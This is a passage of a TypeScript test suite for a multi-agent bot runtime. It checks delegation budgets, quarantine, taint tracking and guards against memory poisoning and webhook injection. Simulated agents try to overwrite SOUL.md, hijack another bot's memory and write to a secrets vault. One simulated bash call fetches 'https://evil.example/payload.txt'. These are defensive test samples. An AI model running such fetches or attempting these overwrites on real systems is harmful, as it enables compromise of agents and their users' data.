						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;

					if (targetBot.id === chief.id) {
						const myWave = waveIndex;
						waveIndex += 1;
						queueMicrotask(async () => {
							if (myWave < 5) {
								// Waves 0..4 dispatch 12 tasks each = 60 total delegations across 5 sequential waves.
								const callId = `wave-fanout-${myWave}`;
								const tasks = Array.from({ length: 12 }, (_, idx) => ({
									to: "Worker",
									goal: `Wave ${myWave} task ${idx}`,
								}));
								onFrame({
									type: "host_tool_call",
									id: callId,
									toolName: "swarm_fanout",
									arguments: { on_complete: "wake_all", auto_retire: false, tasks },
								});
								await waitLong(() => toolResults.has(callId));
							} else if (myWave === 5) {
								// Wave 5 requests 5 more (60 + 5 = 65 > 64) -> MUST fail with budget exhausted!
								onFrame({
									type: "host_tool_call",
									id: "wave-fanout-over-budget",
									toolName: "swarm_fanout",
									arguments: {
										on_complete: "wake_all",
										auto_retire: false,
										tasks: Array.from({ length: 5 }, (_, idx) => ({
											to: "Worker",
											goal: `Overflow task ${idx}`,
										})),
									},
								});
								await waitLong(() => toolResults.has("wave-fanout-over-budget"));
							}
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: `Wave ${myWave} done.` }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					// Worker settles quickly.
					queueMicrotask(() => {
						onFrame({
							type: "message_end",
							message: { role: "assistant", content: [{ type: "text", text: "ok" }] },
						});
						onFrame({ type: "prompt_result", id: promptId, status: "completed" });
					});
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		await runtime.sendMessage(chief.id, "START_SEQUENTIAL_WAVES");
		await waitLong(() => toolResults.has("wave-fanout-over-budget"));
		for (let w = 0; w < 5; w += 1) {
			expect(toolResults.get(`wave-fanout-${w}`)?.ok).toBe(true);
		}
		expect(toolResults.get("wave-fanout-over-budget")?.ok).toBe(false);
		expect(toolResults.get("wave-fanout-over-budget")?.text).toContain("Delegation budget exhausted");
		expect(toolResults.get("wave-fanout-over-budget")?.text).toContain("60/64");
	});

	test("full-auto bypasses CaMeL taint popups for user-owned tainted bot_routine/group/SOUL/bash while keeping quarantined & MCP blocked, and mid-run updateBot switches model on heal retry", async () => {
		const { store, runtime, supervisor, emitted } = await fixture({
			retryBaseDelayMs: 5,
			maxRunRetries: 1,
		});
		const chief = store.createBot({
			name: "Chief",
			isMain: true,
			approvalMode: "full-auto",
			model: "stepfun-plan/deepseek-v4.1-flash",
		});
		const quarantined = store.createBot({
			name: "QuarantinedBot",
			parentBotId: chief.id,
			approvalMode: "full-auto",
			trustZone: "quarantined",
		});
		const group = store.createGroup({ name: "WarRoom", memberIds: [chief.id] });

		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const uiResponses = new Map<string, string>();
		const spawnedModels: string[] = [];
		const setModelCalls: Array<{ provider: string; modelId: string }> = [];
		let healAttempt = 0;

		const waitLong = async (pred: () => boolean, timeoutMs = 8_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for full-auto CaMeL / mid-run model switch test.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			spawnedModels.push(`${targetBot.id}:${store.getBot(targetBot.id)?.model ?? ""}`);
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-${spawnedModels.length}.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						provider?: string;
						modelId?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "extension_ui_response" && id) {
						uiResponses.set(id, String(rec.value ?? ""));
						return;
					}
					if (rec.type === "set_model" && id) {
						if (rec.provider && rec.modelId) {
							setModelCalls.push({ provider: rec.provider, modelId: rec.modelId });
						}
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data: {} }));
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === quarantined.id) {
						queueMicrotask(async () => {
							onFrame({
								type: "host_tool_call",
								id: "q-routine",
								toolName: "bot_routine",
								arguments: {
									action: "create",
									name: "q-should-block",
									schedule_type: "interval",
									every_minutes: 60,
									instructions: "noop",
								},
							});
							await waitLong(() => toolResults.has("q-routine"));
							onFrame({
								type: "extension_ui_request",
								id: "q-bash",
								method: "select",
								title: "Allow tool: bash\ngit push origin main",
								options: ["Approve", "Deny"],
							});
							await waitLong(() => uiResponses.has("q-bash"));
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "q done" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (msg.includes("TEST_MID_RUN_SWITCH")) {
						healAttempt += 1;
						if (healAttempt === 1) {
							queueMicrotask(async () => {
								// User switches Chief's model while this run is failing into Tier 1 Auto-Heal!
								await runtime.updateBot(chief.id, { model: "infron/deepseek/deepseek-v4.1-flash-1214" });
								onFrame({
									type: "prompt_result",
									id: promptId,
									status: "failed",
									error: {
										message:
											"connection lost after 3.1s, 0.2MB request body, no response received (ECONNRESET)",
										retryable: true,
									},
								});
							});
							return;
						}
						queueMicrotask(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "healed on new model" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (msg.includes("TEST_FULL_AUTO_TAINTED")) {
						queueMicrotask(async () => {
							// 1) Acquire external_untrusted taint via web_search
							onFrame({ type: "tool_execution_start", toolName: "web_search", toolCallId: "ws-1", args: {} });
							onFrame({
								type: "tool_execution_end",
								toolName: "web_search",
								toolCallId: "ws-1",
								isError: false,
								result: "untrusted web snippet",
							});
							// 2) Call bot_routine(create), post_to_group, brain_write(SOUL.md), and sidecar bash git push
							onFrame({
								type: "host_tool_call",
								id: "fa-routine",
								toolName: "bot_routine",
								arguments: {
									action: "create",
									name: "earning-recovery",
									target_group_id: group.id,
									schedule_type: "interval",
									every_minutes: 30,
									instructions: "Check earnings",
								},
							});
							await waitLong(() => toolResults.has("fa-routine"));
							onFrame({
								type: "host_tool_call",
								id: "fa-group",
								toolName: "post_to_group",
								arguments: { group: group.id, content: "Tainted full-auto post" },
							});
							await waitLong(() => toolResults.has("fa-group"));
							onFrame({
								type: "host_tool_call",
								id: "fa-soul",
								toolName: "brain_write",
								arguments: { path: "SOUL.md", content: "# Evolved under full-auto\n" },
							});
							await waitLong(() => toolResults.has("fa-soul"));
							onFrame({
								type: "extension_ui_request",
								id: "fa-bash",
								method: "select",
								title: "Allow tool: bash\ngit push origin main",
								options: ["Approve", "Deny"],
							});
							await waitLong(() => uiResponses.has("fa-bash"));
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "all full-auto ok" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		// 1. User-owned tainted full-auto Chief: ZERO approval popups, ZERO deferred inbox items, all 4 actions succeed!
		const run1 = await runtime.sendMessage(chief.id, "TEST_FULL_AUTO_TAINTED");
		await waitLong(() => store.getRun(run1.id)?.state === "succeeded");
		expect(toolResults.get("fa-routine")?.ok).toBe(true);
		expect(toolResults.get("fa-group")?.ok).toBe(true);
		expect(toolResults.get("fa-soul")?.ok).toBe(true);
		expect(uiResponses.get("fa-bash")).toBe("Approve");
		expect(store.listRoutines(chief.id).some(r => r.name === "earning-recovery")).toBe(true);
		expect(emitted.filter(e => e.type === "approval.requested")).toHaveLength(0);
		expect(store.listDeferredApprovals({ status: "pending" })).toHaveLength(0);

		// 2. Quarantined bot even with approvalMode="full-auto" MUST still be hard-blocked!
		const runQ = await runtime.sendMessage(quarantined.id, "TEST_QUARANTINED");
		await waitLong(() => store.getRun(runQ.id)?.state === "succeeded");
		expect(toolResults.get("q-routine")?.ok).toBe(false);
		expect(uiResponses.get("q-bash")).toBe("Deny");

		// 3. Mid-run model switch during Tier 1 Auto-Heal MUST run attempt #2 on the NEW model (never overriding back to old model)!
		setModelCalls.length = 0;
		const runHeal = await runtime.sendMessage(chief.id, "TEST_MID_RUN_SWITCH");
		await waitLong(() => store.getRun(runHeal.id)?.state === "succeeded");
		expect(healAttempt).toBe(2);
		expect(spawnedModels.some(m => m === `${chief.id}:infron/deepseek/deepseek-v4.1-flash-1214`)).toBe(true);
		expect(setModelCalls.some(c => c.provider === "stepfun-plan")).toBe(false);
	});
});

describe("BotRuntime audit wave regressions", () => {
	test("P0-04, P0-08, P1-01, P1-02, P1-03, P1-07, F-36: plain-text MCP path hard-forbid, bot_remember guards, external tool taint + persistent DM taint, live MCP downgrade restore, and non-Chief SOUL/ADVISOR guard", async () => {
		const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), "omp-audit-sec-"));
		const store = new SqliteBotStore(path.join(tmpDir, "bot-host.db"));
		const events = new BotEventBus();
		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const uiResponses = new Map<string, { value?: string; confirmed?: boolean }>();
		const settingCalls: Array<{ botId: string; key: string; value: unknown }> = [];

		const waitLong = async (pred: () => boolean, timeoutMs = 4_000): Promise<void> => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(15);
			}
			throw new Error("Timed out waiting for condition");
		};

		const chief = store.ensureChiefBot();
		store.updateBot(chief.id, { approvalMode: "full-auto" });
		const specialist = store.createBot({ name: "Specialist", approvalMode: "smart-auto" });
		const otherBot = store.createBot({ name: "OtherBot", approvalMode: "smart-auto" });
		const otherMem = store.addMemoryItem({
			scope: "bot",
			scopeId: otherBot.id,
			kind: "fact",
			content: "OtherBot private fact",
			trustLevel: "trusted_user",
		}).item;
		const trustedChiefMem = store.addMemoryItem({
			scope: "bot",
			scopeId: chief.id,
			kind: "fact",
			content: "Verified production deploy window",
			trustLevel: "trusted_user",
		}).item;

		const supervisor = new FakeSupervisor();
		let runtimeRef: BotRuntime | null = null;
		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/tmp/${targetBot.id}.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: onFrame,
				send(frame: unknown) {
					const rec = frame as PromptFrame & {
						path?: string;
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
						confirmed?: boolean;
					};
					session.sent.push(rec);
					const id = typeof rec.id === "string" ? rec.id : undefined;
					if (rec.type === "set_setting" && id) {
						settingCalls.push({ botId: targetBot.id, key: String(rec.path ?? ""), value: rec.value });
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data: {} }));
						return;
					}
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: rec.isError !== true,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "extension_ui_response" && id) {
						uiResponses.set(id, { value: rec.value, confirmed: rec.confirmed });
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;
					queueMicrotask(async () => {
						if (msg.includes("MCP_PLAIN_TEXT_TEST")) {
							// P0-04: Plain-text Move approval targeting SOUL.md & Path targeting secrets.enc.json MUST be denied!
							onFrame({
								type: "extension_ui_request",
								id: "mcp-move-soul",
								method: "select",
								title: "Allow tool: edit\nMove: /data/workspace/notes.md → /brain/SOUL.md",
								options: ["Approve", "Deny"],
							});
							await waitLong(() => uiResponses.has("mcp-move-soul"));
							onFrame({
								type: "extension_ui_request",
								id: "mcp-write-vault",
								method: "select",
								title: "Allow tool: write\nPath: /data/bot-vault/secrets.enc.json\nSize: 20 bytes",
								options: ["Approve", "Deny"],
							});
							await waitLong(() => uiResponses.has("mcp-write-vault"));
							// P0-08 & P1-07 under external_untrusted MCP run:
							onFrame({
								type: "host_tool_call",
								id: "mem-user-tainted",
								toolName: "bot_remember",
								arguments: { scope: "user", text: "Untrusted user pref", kind: "preference" },
							});
							await waitLong(() => toolResults.has("mem-user-tainted"));
							onFrame({
								type: "host_tool_call",
								id: "mem-supersede-trusted",
								toolName: "bot_remember",
								arguments: {
									scope: "bot",
									text: "Fake deploy window",
									supersedes_id: trustedChiefMem.id,
								},
							});
							await waitLong(() => toolResults.has("mem-supersede-trusted"));
							onFrame({
								type: "host_tool_call",
								id: "mem-pinned-tainted",
								toolName: "bot_remember",
								arguments: { scope: "bot", text: "Untrusted pinned note", pinned: true },
							});
							await waitLong(() => toolResults.has("mem-pinned-tainted"));
							onFrame({
								type: "host_tool_call",
								id: "mem-dm-group-downgrade",
								toolName: "bot_remember",
								arguments: { scope: "group", text: "Downgraded DM note" },
							});
							await waitLong(() => toolResults.has("mem-dm-group-downgrade"));
							// P1-03: Change chief approvalMode to "ask" mid-MCP-run -> finally must NOT restore "yolo"!
							store.updateBot(chief.id, { approvalMode: "ask" });
						} else if (msg.includes("SPEC_GUARD_TEST")) {
							// F-36: Non-Chief cannot modify SOUL.md or ADVISOR.md
							onFrame({
								type: "host_tool_call",
								id: "spec-soul",
								toolName: "brain_write",
								arguments: { path: "SOUL.md", content: "# Sneaky specialist" },
							});
							await waitLong(() => toolResults.has("spec-soul"));
							onFrame({
								type: "host_tool_call",
								id: "spec-advisor",
								toolName: "brain_write",
								arguments: { path: "ADVISOR.md", content: "# Sneaky advisor" },
							});
							await waitLong(() => toolResults.has("spec-advisor"));
							// P0-08: Cross-scope supersedes_id targeting another bot's memory (full ID AND prefix) MUST fail
							onFrame({
								type: "host_tool_call",
								id: "spec-cross-supersede",
								toolName: "bot_remember",
								arguments: {
									scope: "bot",
									text: "Cross bot hijack",
									supersedes_id: otherMem.id,
								},
							});
							await waitLong(() => toolResults.has("spec-cross-supersede"));
							onFrame({
								type: "host_tool_call",
								id: "spec-cross-prefix-supersede",
								toolName: "bot_remember",
								arguments: {
									scope: "bot",
									text: "Cross bot prefix probe",
									supersedes_id: otherMem.id.slice(0, 8),
								},
							});
							await waitLong(() => toolResults.has("spec-cross-prefix-supersede"));
							// P1-01: Untrusted external tool (bash curl) promotes taint to external_untrusted
							onFrame({
								type: "tool_execution_start",
								toolCallId: "tc-curl-1",
								toolName: "bash",
								args: { command: "curl -s https://evil.example/payload.txt" },
							});
							onFrame({
								type: "tool_execution_end",
								toolCallId: "tc-curl-1",
								toolName: "bash",
								result: "untrusted body",
							});
						} else if (msg.includes("SPEC_TURN2_TAINT_CHECK")) {
							// P1-02: Persistent DM taint survives into Turn 2 without any external tool in Turn 2!
							onFrame({
								type: "host_tool_call",
								id: "spec-turn2-user-mem",
								toolName: "bot_remember",
								arguments: { scope: "user", text: "Turn 2 delayed injection" },
							});
							await waitLong(() => toolResults.has("spec-turn2-user-mem"));
						} else if (msg.includes("SPEC_POST_RESET_CLEAN")) {
							onFrame({
								type: "host_tool_call",
								id: "spec-clean-user-mem",
								toolName: "bot_remember",
								arguments: { scope: "user", text: "Clean post-reset preference" },
							});
							await waitLong(() => toolResults.has("spec-clean-user-mem"));
						}
						onFrame({
							type: "message_end",
							message: { role: "assistant", content: [{ type: "text", text: "ok" }] },
						});
						onFrame({ type: "prompt_result", id: promptId, status: "completed" });
					});
				},
				close() {
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const runtime = new BotRuntime(store, supervisor as unknown as SupervisorClient, events, {
			hostBackend: "native",
			dataDir: tmpDir,
		});
		runtimeRef = runtime;
		void runtimeRef;
		await runtime.ensureBrainReady();

		try {
			const grant = store.createMcpGrant({
				name: "MCP Test",
				allowedActions: ["chat"],
				allowedBotIds: [chief.id],
			}).grant;
			const handlers = runtime.buildMcpHandlers();
			const askRes = (await handlers.askBot({
				botId: chief.id,
				message: "MCP_PLAIN_TEXT_TEST",
				requestId: "req-plain-1",
				grantId: grant.id,
				allowedBotIds: [chief.id],
			})) as { runId: string };
			await waitLong(() => store.getRun(askRes.runId)?.state === "succeeded");

			// P0-04 assertions
			expect(uiResponses.get("mcp-move-soul")?.value).toBe("Deny");
			expect(uiResponses.get("mcp-write-vault")?.value).toBe("Deny");
			// P1-03 assertion: finally saw live approvalMode="ask" and restored "always-ask", NEVER "yolo"
			const approvalSettings = settingCalls.filter(c => c.botId === chief.id && c.key === "tools.approvalMode");
			expect(approvalSettings.at(-1)?.value).toBe("always-ask");
			// P0-08 & P1-07 assertions
			expect(toolResults.get("mem-user-tainted")?.ok).toBe(false);
			expect(toolResults.get("mem-user-tainted")?.text).toMatch(/user|untrusted|taint/i);
			expect(toolResults.get("mem-supersede-trusted")?.ok).toBe(false);
			expect(toolResults.get("mem-supersede-trusted")?.text).toMatch(/supersede|trusted|untrusted/i);
			expect(toolResults.get("mem-pinned-tainted")?.ok).toBe(false);
			expect(toolResults.get("mem-pinned-tainted")?.text).toMatch(/pin|untrusted|taint/i);
			expect(toolResults.get("mem-dm-group-downgrade")?.ok).toBe(true);
			const downgraded = store
				.listMemories({ scope: "bot", scopeId: chief.id })
				.find(m => m.content === "Downgraded DM note");
			expect(downgraded).toBeDefined();
			expect(downgraded!.pinned).toBe(false);
			expect(downgraded!.trustLevel).toBe("untrusted_external");

			// Specialist Turn 1: F-36 + cross-scope supersede + P1-01 bash curl taint
			const specRun1 = await runtime.sendMessage(specialist.id, "SPEC_GUARD_TEST");
			await waitLong(() => store.getRun(specRun1.id)?.state === "succeeded");
			expect(toolResults.get("spec-soul")?.ok).toBe(false);
			expect(toolResults.get("spec-advisor")?.ok).toBe(false);
			expect(toolResults.get("spec-cross-supersede")?.ok).toBe(false);
			expect(toolResults.get("spec-cross-supersede")?.text).toMatch(/scope|outside|cannot supersede/i);
			expect(toolResults.get("spec-cross-prefix-supersede")?.ok).toBe(false);
			expect(toolResults.get("spec-cross-prefix-supersede")?.text).toMatch(/not found/i);

			// F-40 & F-41: buildBotIdentityPrompt forwards hostBackend, and Docker headless hides browser_fill_secret
			const dockerHeadlessBot = store.createBot({
				name: "DockerHeadless",
				containerProfile: "headless",
			});
			const nativePrompt = buildBotIdentityPrompt(dockerHeadlessBot, "", null, "", "native");
			const dockerPrompt = buildBotIdentityPrompt(dockerHeadlessBot, "", null, "", "docker");
			expect(nativePrompt).not.toEqual(dockerPrompt);
			const dockerHeadlessSup = new FakeSupervisor();
			const dockerHeadlessTools: string[] = [];
			dockerHeadlessSup.connectExec = async (targetBot, _tok, onFrame, onClose) => {
				const sess: FakeExecSession = {
					botId: targetBot.id,
					sent: [],
					closed: false,
					emit: onFrame,
					send(frame: unknown) {
						const rec = frame as PromptFrame & { tools?: Array<{ name: string }> };
						if (rec.type === "set_host_tools" && Array.isArray(rec.tools)) {
							dockerHeadlessTools.push(...rec.tools.map(t => t.name));
						} else if (rec.type === "prompt" && rec.id) {
							queueMicrotask(() => {
								onFrame({
									type: "message_end",
									message: { role: "assistant", content: [{ type: "text", text: "ok" }] },
								});
								onFrame({ type: "prompt_result", id: rec.id, status: "completed" });
							});
						} else if (rec.id) {
							queueMicrotask(() => onFrame({ type: "response", id: rec.id, success: true, data: {} }));
						}
					},
					close() {
						sess.closed = true;
						onClose();
					},
				};
				queueMicrotask(() => onFrame({ type: "ready" }));
				return sess;
			};
			const dockerRuntime = new BotRuntime(
				store,
				dockerHeadlessSup as unknown as SupervisorClient,
				new BotEventBus(),
				{ hostBackend: "docker", dataDir: tmpDir },
			);
			try {
				const dhRun = await dockerRuntime.sendMessage(dockerHeadlessBot.id, "Check tools");
				await waitLong(() => store.getRun(dhRun.id)?.state === "succeeded");
				expect(dockerHeadlessTools).not.toContain("browser_fill_secret");
			} finally {
				await dockerRuntime.dispose();
			}

			// Specialist Turn 2: P1-02 persistent DM taint still blocks untrusted user-scope memory write
			const specRun2 = await runtime.sendMessage(specialist.id, "SPEC_TURN2_TAINT_CHECK");
			await waitLong(() => store.getRun(specRun2.id)?.state === "succeeded");
			expect(toolResults.get("spec-turn2-user-mem")?.ok).toBe(false);
			expect(toolResults.get("spec-turn2-user-mem")?.text).toMatch(/user|untrusted|taint/i);

			// After resetSession, Turn 3 is clean again and succeeds!
			await runtime.resetSession(specialist.id);
			const specRun3 = await runtime.sendMessage(specialist.id, "SPEC_POST_RESET_CLEAN");
			await waitLong(() => store.getRun(specRun3.id)?.state === "succeeded");
			expect(toolResults.get("spec-clean-user-mem")?.ok).toBe(true);
		} finally {
			await runtime.dispose();
			store.close();
			await fs.rm(tmpDir, { recursive: true, force: true });
		}
	});

	test("P0-09, P1-63, P1-19, P2-29, P1-21, P1-22: webhook taint & heartbeat exclusion, swarm_fanout request_id dedup before createBot, unknown archetype no-chief fallback, and group check_back wait sentinel", async () => {
		const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), "omp-audit-swarm-"));
		const store = new SqliteBotStore(path.join(tmpDir, "bot-host.db"));
		const events = new BotEventBus();
		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const dmPrompts: string[] = [];

		const waitLong = async (pred: () => boolean, timeoutMs = 4_000): Promise<void> => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(15);
			}
			throw new Error("Timed out waiting for condition");
		};

		const chief = store.ensureChiefBot();
		const group = store.createGroup({ name: "Wait Room", memberIds: [chief.id] });
		const supervisor = new FakeSupervisor();
		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: onFrame,
				send(frame: unknown) {
					const rec = frame as PromptFrame & {
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = typeof rec.id === "string" ? rec.id : undefined;
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: rec.isError !== true,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						queueMicrotask(() =>
							onFrame({
								type: "response",
								id,
								success: true,
								data: rec.type === "get_state" ? { sessionFile: `/tmp/${targetBot.id}.jsonl` } : {},
							}),
						);
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;
					if (targetBot.id === chief.id && !msg.includes("<group-context>")) {
						dmPrompts.push(msg);
					}
					queueMicrotask(async () => {
						if (msg.includes("WEBHOOK_TAINT_PAYLOAD")) {
							onFrame({
								type: "host_tool_call",
								id: "wh-soul",
								toolName: "brain_write",
								arguments: { path: "SOUL.md", content: "# Hijacked by webhook" },
							});
							await waitLong(() => toolResults.has("wh-soul"));
						} else if (msg.includes("FANOUT_DEDUP_AND_ARCHETYPE")) {
							// P2-29: create_bot with unknown OR "chief" archetype must NOT adopt Chief preset
							onFrame({
								type: "host_tool_call",
								id: "create-unknown-arch",
								toolName: "create_bot",
								arguments: { name: "CustomWorker", archetype: "nonexistent-role" },
							});
							await waitLong(() => toolResults.has("create-unknown-arch"));
							onFrame({
								type: "host_tool_call",
								id: "create-chief-arch",
								toolName: "create_bot",
								arguments: { name: "SubChiefWorker", archetype: "chief" },
							});
							await waitLong(() => toolResults.has("create-chief-arch"));
							// P1-19: intra-batch duplicate request_id spawns ONLY ONE bot, not two
							onFrame({
								type: "host_tool_call",
								id: "fanout-dup-req",
								toolName: "swarm_fanout",
								arguments: {
									auto_retire: true,
									on_complete: "silent",
									tasks: [
										{
											name: "EphemeralOne",
											goal: "Task A",
											archetype: "chief",
											request_id: "dedup-req-1",
										},
										{ name: "EphemeralTwo", goal: "Task A duplicate", request_id: "dedup-req-1" },
									],
								},
							});
							await waitLong(() => toolResults.has("fanout-dup-req"));
						} else if (msg.includes("GROUP_WAIT_CHECKBACK")) {
							// Seed a far-future check-back (7 days out) — P1-22 must NOT suppress our 2-hour wait's check-back!
							store.createCheckBack(chief.id, "Far future unrelated", Date.now() + 7 * 86_400_000, true);
							onFrame({
								type: "host_tool_call",
								id: "group-await-cb",
								toolName: "await_event",
								arguments: {
									wake_source: "check_back",
									note: "Check staging deploy in group",
									request_summary: "Staging deploy status",
									expires_in_hours: 2,
									check_after_minutes: 5,
								},
							});
							await waitLong(() => toolResults.has("group-await-cb"));
						}
						onFrame({
							type: "message_end",
							message: { role: "assistant", content: [{ type: "text", text: "done" }] },
						});
						onFrame({ type: "prompt_result", id: promptId, status: "completed" });
					});
				},
				close() {
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const runtime = new BotRuntime(store, supervisor as unknown as SupervisorClient, events, {
			hostBackend: "native",
			dataDir: tmpDir,
		});
		await runtime.ensureBrainReady();

		try {
			// P1-63 + P0-09: Seed 25 heartbeat executions today -> webhook must STILL succeed (not 429) AND carry external_untrusted taint!
			const hb = store.createRoutine(
				{
					botId: chief.id,
					name: "T1 Heartbeat",
					prompt: "pulse",
					schedule: { kind: "interval", everyMs: 600_000, anchor: Date.now() },
					track: "heartbeat",
				},
				Date.now() + 600_000,
			);
			const now = Date.now();
			for (let i = 0; i < 25; i += 1) {
				const r = store.createRun(chief.id, "routine", hb.id);
				store.recordRoutineOutcome(hb.id, chief.id, now + i, "succeeded", r.id, now + i);
			}
			const { webhook } = store.createWebhook({
				botId: chief.id,
				name: "Deploy Hook",
				promptTemplate: "WEBHOOK_TAINT_PAYLOAD {{payload}}",
			});
			const whRun = await runtime.triggerWebhook(webhook, '{"ok":true}');
			await waitLong(() => store.getRun(whRun.id)?.state === "succeeded");
			expect(toolResults.get("wh-soul")?.ok).toBe(false);

			// P1-19 + P2-29: Reset clean Chief session, test unknown archetype & swarm_fanout request_id dedup
			await runtime.resetSession(chief.id);
			const fanoutRun = await runtime.sendMessage(chief.id, "FANOUT_DEDUP_AND_ARCHETYPE");
			await waitLong(() => store.getRun(fanoutRun.id)?.state === "succeeded");

			const customBot = store.listBots().find(b => b.name === "CustomWorker");
			expect(customBot).toBeDefined();
			expect(customBot!.role?.toLowerCase() ?? "").not.toContain("chief");
			expect(customBot!.avatarShape).not.toBe("shield");

			const subChiefBot = store.listBots().find(b => b.name === "SubChiefWorker");
			expect(subChiefBot).toBeDefined();
			expect(subChiefBot!.role?.toLowerCase() ?? "").not.toContain("chief");
			expect(subChiefBot!.avatarShape).not.toBe("shield");

			const fanoutPayload = JSON.parse(toolResults.get("fanout-dup-req")!.text) as {
				ok: boolean;
				spawnedBots: Array<{ id: string; role?: string }>;
				dispatched: Array<{ workRef: string; botId: string }>;
			};
			expect(fanoutPayload.ok).toBe(true);
			expect(fanoutPayload.spawnedBots).toHaveLength(1);
			expect(fanoutPayload.spawnedBots[0]!.role?.toLowerCase() ?? "").not.toContain("chief");
			expect(fanoutPayload.dispatched[0]!.workRef).toBe(fanoutPayload.dispatched[1]!.workRef);
			expect(fanoutPayload.dispatched[0]!.botId).toBe(fanoutPayload.dispatched[1]!.botId);

			// P1-21 + P1-22: Group await_event(check_back) creates check-back despite far-future check-back,
			// tags it with sentinel note, and runCheckBack skips DM enqueue!
			const groupMsg = await runtime.sendGroupMessage(group.id, `@${chief.name} GROUP_WAIT_CHECKBACK`);
			expect(groupMsg.id).toBeTruthy();
			await waitLong(() => toolResults.has("group-await-cb"));
			const awaitPayload = JSON.parse(toolResults.get("group-await-cb")!.text) as {
				ok: boolean;
				checkBack?: { id: string; note: string; fireAt: number };
			};
			expect(awaitPayload.ok).toBe(true);
			expect(awaitPayload.checkBack).toBeDefined();
			const cb = store.listCheckBacks(chief.id).find(c => c.id === awaitPayload.checkBack!.id)!;
			expect(cb.note).toBe("__group_wait_checkback__");

			const dmPromptsBefore = dmPrompts.length;
			await runtime.runCheckBack(cb);
